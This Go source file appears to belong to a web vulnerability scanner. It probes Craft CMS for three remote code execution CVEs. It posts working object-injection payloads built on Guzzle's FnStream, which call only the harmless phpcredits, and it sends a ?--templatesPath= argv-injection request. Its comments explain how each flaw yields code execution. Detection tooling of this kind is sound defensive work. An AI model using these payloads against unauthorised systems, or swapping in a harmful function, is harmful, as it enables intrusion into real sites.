package apps

import (
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(CraftCMS{}) }

const (
	ruleCraftConditions = "app.craftcms.cve-2023-41892"
	ruleCraftTransform  = "app.craftcms.cve-2025-32432"
	ruleCraftArgv       = "app.craftcms.cve-2024-56145"
)

// craftCredits is phpcredits()'s heading.
const craftCredits = "<h1>PHP Credits</h1>" //nolint:gosec // a page heading, not a credential

// CraftCMS checks Craft CMS for CVE-2023-41892 (4.0.0-RC1 to 4.4.14):
// its conditions/render action, open to anyone, builds a condition from
// the request's config, and Yii attaches whatever behavior the config
// names ("as <name>"), with any class and properties, so anyone builds
// objects of their choosing; with Guzzle's FnStream, whose destructor
// calls a function it's given, they run code.
//
// On a site that names itself Craft (X-Powered-By: Craft CMS), it posts
// the action twice: a plain user condition (control), then one with an
// FnStream behavior whose close function is phpcredits, which prints
// PHP's credits page and does nothing else. The credits in the second
// answer and not the first mean the object was built and its function
// called. 4.4.15 refuses the config (400).
//
// CVE-2025-32432 (through 4.14.14 and 5.6.16): the image transform action
// (assets/generate-transform), open to anyone with the CSRF token any page
// hands out, builds the transform from the request's handle, behaviors
// included: the same FnStream calling phpcredits, posted with the token
// from the login page (a plain transform the control). 5.6.17 builds no
// behaviors.
//
// CVE-2024-56145 (before 4.13.2 and 5.5.2, where PHP's register_argc_argv
// is on, as PHP's Docker images ship): Craft reads its command line
// options from the query string, so ?--templatesPath= points its templates
// anywhere, an FTP server's included (code run). It asks the home page
// with --templatesPath set to a random directory under /proc, which
// can't exist or be made (Craft 4 creates the directory first): not
// found, twice with two directories, where the page answers (and a
// single-dash control does too), means Craft took the option.
type CraftCMS struct{}

func (CraftCMS) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.craftcms",
		Name: "Craft CMS remote code execution (CVE-2023-41892, CVE-2025-32432, CVE-2024-56145)",
		Description: "On Craft CMS, posts conditions/render with a behavior that builds Guzzle's FnStream to call " +
			"phpcredits (which only prints PHP's credits), and the image transform action the same; asks the home page " +
			"with ?--templatesPath= a missing directory (register_argc_argv). Credits, or the page not found, mean anyone runs code.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "craftcms", "php", "rce"},
		Rules:         []string{ruleCraftConditions, ruleCraftTransform, ruleCraftArgv},
	}
}

func (CraftCMS) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.String())
	if err != nil || !strings.Contains(home.Response.Header.Get("X-Powered-By"), "Craft CMS") {
		return nil
	}
	craftConditions(ctx, env)
	craftTransform(ctx, env)
	craftArgv(ctx, env, home)
	return nil
}

// craftConditions is CVE-2023-41892's probe.
func craftConditions(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/index.php"}).String()
	const field = `yw[userCondition]`
	send := func(config string) *httpx.Exchange {
		form := url.Values{"action": {"conditions/render"}, field: {`craft\elements\conditions\users\UserCondition`}, "config": {config}}
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	ctl := send(`{"name":"` + field + `"}`)
	if ctl == nil || strings.Contains(string(ctl.Body), craftCredits) {
		return
	}
	payload := `{"name":"` + field + `","as yawast":{"class":"\\GuzzleHttp\\Psr7\\FnStream","__construct()":[{"close":null}],"_fn_close":"phpcredits"}}`
	ex := send(payload)
	if ex == nil || !strings.Contains(string(ex.Body), craftCredits) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = payload
	ev.Highlight = craftCredits
	ev.Related = append(ev.Related, ctl.Exchange("The control: a plain condition, no credits"))
	ev.Data = map[string]string{"shown": "conditions/render built Guzzle's FnStream from the request's config (an \"as\" " +
		"behavior) and its destructor called phpcredits: PHP's credits page is in the answer, and not in the control's"}
	env.Emit(finding.Finding{RuleID: ruleCraftConditions, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "config", ParameterIn: "body"},
		Evidence: ev})
}

var craftCSRF = regexp.MustCompile(`csrfTokenValue":"([^"]+)"`)

// craftTransform is CVE-2025-32432's probe: assets/generate-transform with
// an FnStream behavior in the handle, after a plain handle (control).
func craftTransform(ctx context.Context, env *engine.Env) {
	login, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/index.php", RawQuery: "p=admin/login"}).String())
	if err != nil {
		return
	}
	m := craftCSRF.FindSubmatch(login.Body)
	if m == nil {
		return
	}
	var cookies []string
	for _, c := range login.Response.Cookies() {
		cookies = append(cookies, c.Name+"="+c.Value)
	}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/index.php", RawQuery: "p=admin/actions/assets/generate-transform"}).String()
	send := func(handle string) *httpx.Exchange {
		body := `{"assetId":1,"handle":{"width":123,"height":123` + handle + `}}`
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(body))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Accept", "application/json")
		req.Header.Set("X-CSRF-Token", string(m[1]))
		req.Header.Set("Cookie", strings.Join(cookies, "; "))
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	ctl := send("")
	if ctl == nil || strings.Contains(string(ctl.Body), craftCredits) {
		return
	}
	const behavior = `,"as yawast":{"class":"craft\\behaviors\\FieldLayoutBehavior","__class":"GuzzleHttp\\Psr7\\FnStream",` +
		`"__construct()":[[]],"_fn_close":"phpcredits"}`
	ex := send(behavior)
	if ex == nil || !strings.Contains(string(ex.Body), craftCredits) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = `{"assetId":1,"handle":{"width":123,"height":123` + behavior + `}}`
	ev.Highlight = craftCredits
	ev.Related = append(ev.Related, ctl.Exchange("The control: a plain transform, no credits"))
	ev.Data = map[string]string{"shown": "assets/generate-transform built Guzzle's FnStream from the request's handle (an \"as\" " +
		"behavior) and its destructor called phpcredits: PHP's credits page is in the answer, and not in the control's"}
	env.Emit(finding.Finding{RuleID: ruleCraftTransform, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "handle", ParameterIn: "body"},
		Evidence: ev})
}

// craftArgv is CVE-2024-56145's probe: the home page with ?--templatesPath=
// a missing directory, against the page and a single-dash control.
func craftArgv(ctx context.Context, env *engine.Env, home *httpx.Exchange) {
	if home.Response.StatusCode != http.StatusOK {
		return
	}
	ask := func(q string) *httpx.Exchange {
		ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/", RawQuery: q}).String())
		if err != nil {
			return nil
		}
		return ex
	}
	// Under /proc, where no directory can be made: Craft 4 creates the
	// directory an option names before it looks.
	dir := func() string { return "/proc/yawast-" + strings.ToLower(inject.Letters(10)) }
	ctl := ask("-templatesPath=" + dir())
	if ctl == nil || ctl.Response.StatusCode != http.StatusOK {
		return
	}
	var probe *httpx.Exchange
	var q string
	for range 2 {
		q = "--templatesPath=" + dir()
		probe = ask(q)
		if probe == nil || probe.Response.StatusCode != http.StatusNotFound {
			return
		}
	}
	ev := probe.Evidence()
	ev.Payload = "?" + q
	ev.Related = append(ev.Related, ctl.Exchange("The control: a single dash, the page as usual"))
	ev.Data = map[string]string{"shown": "the home page answered 404 with ?--templatesPath= a missing directory (twice, two " +
		"directories), where it answers 200, and with a single dash too: Craft read its templates path from the query string"}
	env.Emit(finding.Finding{RuleID: ruleCraftArgv, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: probe.Request.URL.String(), Method: http.MethodGet, Parameter: "--templatesPath", ParameterIn: "query"},
		Evidence: ev})
}
